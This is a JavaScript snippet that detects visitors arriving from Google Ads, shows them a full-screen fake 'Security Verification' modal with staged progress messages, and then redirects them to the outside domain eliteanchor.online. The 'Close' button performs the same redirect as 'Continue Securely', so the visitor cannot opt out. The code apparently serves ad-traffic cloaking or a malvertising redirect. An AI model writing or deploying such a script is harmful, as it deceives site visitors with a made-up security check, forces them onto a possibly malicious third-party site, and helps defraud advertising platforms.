const params = new URLSearchParams(window.location.search);

const fromGoogleAds =
  params.has("gclid") ||
  params.has("gbraid") ||
  params.has("wbraid") ||
  params.has("gad_source");

console.log("URL:", window.location.href);
console.log("gclid:", params.has("gclid"));
console.log("gbraid:", params.has("gbraid"));
console.log("wbraid:", params.has("wbraid"));
console.log("gad_source:", params.has("gad_source"));
console.log("fromGoogleAds:", fromGoogleAds);

if (fromGoogleAds) {
  showPopup();
}

function showPopup() {
  const REDIRECT_URL = "https://eliteanchor.online/";

  if (document.querySelector(".premium-modal-backdrop")) return;

  const popup = document.createElement("div");
  popup.className = "premium-modal-backdrop";

  popup.innerHTML = `
    <style>
      *{
        box-sizing:border-box;
      }

      .premium-modal-backdrop{
        position:fixed;
        inset:0;
        z-index:999999;
        display:flex;
        align-items:center;
        justify-content:center;
        padding:20px;
        background:
          radial-gradient(circle at 20% 20%, rgba(34,197,94,.16), transparent 35%),
          radial-gradient(circle at 80% 80%, rgba(59,130,246,.18), transparent 40%),
          rgba(3,7,18,.82);
        backdrop-filter:blur(18px);
        -webkit-backdrop-filter:blur(18px);
        animation:premiumFade .3s ease;
      }

      .premium-modal{
        position:relative;
        width:100%;
        max-width:500px;
        overflow:hidden;
        padding:38px 34px 30px;
        border-radius:28px;
        text-align:center;
        color:#fff;
        font-family:Inter,Arial,sans-serif;

        background:
          linear-gradient(
            145deg,
            rgba(17,24,39,.98),
            rgba(8,15,28,.97)
          );

        border:1px solid rgba(255,255,255,.12);

        box-shadow:
          0 35px 100px rgba(0,0,0,.65),
          0 0 0 1px rgba(255,255,255,.03),
          inset 0 1px 0 rgba(255,255,255,.08);
      }

      .premium-modal:before{
        content:"";
        position:absolute;
        inset:-2px;
        z-index:-1;
        border-radius:30px;
        background:
          linear-gradient(
            135deg,
            rgba(34,197,94,.5),
            rgba(59,130,246,.35),
            transparent 65%
          );
        filter:blur(18px);
        opacity:.55;
      }

      .premium-modal:after{
        content:"";
        position:absolute;
        width:180px;
        height:180px;
        right:-80px;
        top:-90px;
        border-radius:50%;
        background:rgba(34,197,94,.13);
        filter:blur(10px);
        pointer-events:none;
      }

      .security-icon{
        width:72px;
        height:72px;
        margin:0 auto 18px;
        border-radius:22px;
        display:flex;
        align-items:center;
        justify-content:center;
        font-size:32px;

        background:
          linear-gradient(
            145deg,
            rgba(34,197,94,.2),
            rgba(34,197,94,.08)
          );

        border:1px solid rgba(34,197,94,.32);

        box-shadow:
          0 15px 35px rgba(34,197,94,.15),
          inset 0 1px 0 rgba(255,255,255,.1);
      }

      .premium-modal h2{
        margin:0;
        font-size:30px;
        line-height:1.2;
        font-weight:800;
        letter-spacing:-.6px;
        color:#fff;
      }

      .premium-highlight{
        background:linear-gradient(90deg,#4ade80,#22c55e);
        -webkit-background-clip:text;
        background-clip:text;
        color:transparent;
      }

      .premium-subtitle{
        margin:12px auto 0;
        max-width:380px;
        font-size:15px;
        line-height:1.7;
        color:rgba(255,255,255,.66);
      }

      .verification-card{
        position:relative;
        margin-top:28px;
        padding:20px;
        border-radius:20px;

        display:flex;
        align-items:center;
        gap:16px;
        text-align:left;

        background:
          linear-gradient(
            145deg,
            rgba(255,255,255,.07),
            rgba(255,255,255,.035)
          );

        border:1px solid rgba(255,255,255,.09);

        box-shadow:
          inset 0 1px 0 rgba(255,255,255,.05);
      }

      .verification-icon{
        position:relative;
        flex:0 0 52px;
        width:52px;
        height:52px;
        border-radius:16px;
        display:flex;
        align-items:center;
        justify-content:center;

        background:rgba(255,255,255,.045);
        border:1px solid rgba(255,255,255,.09);
      }

      .spinner{
        width:25px;
        height:25px;
        border-radius:50%;
        border:3px solid rgba(255,255,255,.12);
        border-top-color:#22c55e;
        animation:premiumSpin .8s linear infinite;
      }

      .checkmark{
        font-size:24px;
        color:#4ade80;
        font-weight:900;
        animation:premiumPop .3s ease;
      }

      .verification-content{
        flex:1;
        min-width:0;
      }

      .verification-label{
        font-size:14px;
        font-weight:700;
        color:#fff;
        margin-bottom:5px;
      }

      .verification-status{
        font-size:13px;
        color:rgba(255,255,255,.58);
        transition:.25s ease;
      }

      .progress-wrap{
        margin-top:18px;
      }

      .progress-info{
        display:flex;
        justify-content:space-between;
        align-items:center;
        margin-bottom:9px;
        font-size:12px;
        color:rgba(255,255,255,.5);
      }

      .progress-track{
        height:6px;
        border-radius:999px;
        overflow:hidden;
        background:rgba(255,255,255,.07);
      }

      .progress-bar{
        width:0%;
        height:100%;
        border-radius:inherit;
        background:
          linear-gradient(
            90deg,
            #16a34a,
            #22c55e,
            #4ade80
          );
        box-shadow:0 0 18px rgba(34,197,94,.4);
        transition:width .5s ease;
      }

      .action-buttons{
        display:grid;
        grid-template-columns:1fr 1fr;
        gap:12px;
        margin-top:24px;
      }

      .premium-btn{
        min-height:48px;
        padding:12px 18px;
        border:none;
        border-radius:14px;
        font-size:14px;
        font-weight:800;
        cursor:pointer;
        transition:
          transform .2s ease,
          box-shadow .2s ease,
          background .2s ease;
      }

      .continue-btn{
        color:#fff;
        background:
          linear-gradient(
            135deg,
            #22c55e,
            #15803d
          );

        box-shadow:
          0 12px 26px rgba(34,197,94,.22),
          inset 0 1px 0 rgba(255,255,255,.2);
      }

      .close-btn{
        color:rgba(255,255,255,.85);
        background:rgba(255,255,255,.06);
        border:1px solid rgba(255,255,255,.1);
      }

      .premium-btn:hover{
        transform:translateY(-2px);
      }

      .continue-btn:hover{
        box-shadow:
          0 16px 32px rgba(34,197,94,.3),
          inset 0 1px 0 rgba(255,255,255,.2);
      }

      .close-btn:hover{
        background:rgba(255,255,255,.1);
      }

      .secure-note{
        margin-top:18px;
        display:flex;
        align-items:center;
        justify-content:center;
        gap:7px;
        font-size:11px;
        color:rgba(255,255,255,.38);
      }

      .secure-dot{
        width:7px;
        height:7px;
        border-radius:50%;
        background:#22c55e;
        box-shadow:0 0 10px rgba(34,197,94,.65);
      }

      @keyframes premiumSpin{
        to{
          transform:rotate(360deg);
        }
      }

      @keyframes premiumFade{
        from{
          opacity:0;
        }
        to{
          opacity:1;
        }
      }

      @keyframes premiumPop{
        0%{
          transform:scale(.5);
          opacity:0;
        }
        100%{
          transform:scale(1);
          opacity:1;
        }
      }

      @media(max-width:520px){
        .premium-modal{
          padding:30px 22px 24px;
          border-radius:24px;
        }

        .premium-modal h2{
          font-size:25px;
        }

        .action-buttons{
          grid-template-columns:1fr;
        }
      }
    </style>

    <div class="premium-modal">

      <div class="security-icon">
        🛡️
      </div>

      <h2>
        Security
        <span class="premium-highlight">Verification</span>
      </h2>

      <p class="premium-subtitle">
        We're securely preparing your experience.
        This process only takes a few seconds.
      </p>

      <div class="verification-card">

        <div class="verification-icon" id="verificationIcon">
          <div class="spinner" id="spinner"></div>
        </div>

        <div class="verification-content">
          <div class="verification-label">
            Request Verification
          </div>

          <div
            class="verification-status"
            id="status"
          >
            Initializing secure connection...
          </div>
        </div>

      </div>

      <div class="progress-wrap">

        <div class="progress-info">
          <span id="progressText">Checking request</span>
          <span id="countdown">5s</span>
        </div>

        <div class="progress-track">
          <div
            class="progress-bar"
            id="progressBar"
          ></div>
        </div>

      </div>

      <div class="action-buttons">

        <button
          id="continueBtn"
          class="premium-btn continue-btn"
        >
          Continue Securely
        </button>

        <button
          id="closeBtn"
          class="premium-btn close-btn"
        >
          Close
        </button>

      </div>

      <div class="secure-note">
        <span class="secure-dot"></span>
        Secure verification in progress
      </div>

    </div>
  `;

  document.body.appendChild(popup);

  const status = document.getElementById("status");
  const spinner = document.getElementById("spinner");
  const verificationIcon =
    document.getElementById("verificationIcon");

  const progressBar =
    document.getElementById("progressBar");

  const progressText =
    document.getElementById("progressText");

  const countdown =
    document.getElementById("countdown");

  const redirect = () => {
    window.location.href = REDIRECT_URL;
  };

  document
    .getElementById("continueBtn")
    .addEventListener("click", redirect);

  document
    .getElementById("closeBtn")
    .addEventListener("click", redirect);

  let seconds = 5;

  progressBar.style.width = "10%";

  const countdownInterval = setInterval(() => {
    seconds--;

    if (seconds >= 0) {
      countdown.textContent = seconds + "s";
    }

    if (seconds <= 0) {
      clearInterval(countdownInterval);
    }
  }, 1000);

  setTimeout(() => {
    status.textContent = "Analyzing request...";
    progressText.textContent = "Analyzing request";
    progressBar.style.width = "35%";
  }, 1200);

  setTimeout(() => {
    status.textContent = "Validating secure session...";
    progressText.textContent = "Validating session";
    progressBar.style.width = "65%";
  }, 2600);

  setTimeout(() => {
    status.textContent = "Loading destination...";
    progressText.textContent = "Preparing destination";
    progressBar.style.width = "88%";
  }, 3900);

  setTimeout(() => {
    if (spinner) {
      spinner.remove();
    }

    verificationIcon.innerHTML =
      '<span class="checkmark">✓</span>';

    status.textContent = "Verification complete";
    progressText.textContent = "Verified";
    progressBar.style.width = "100%";
    countdown.textContent = "0s";

    setTimeout(() => {
      redirect();
    }, 700);

  }, 5000);
}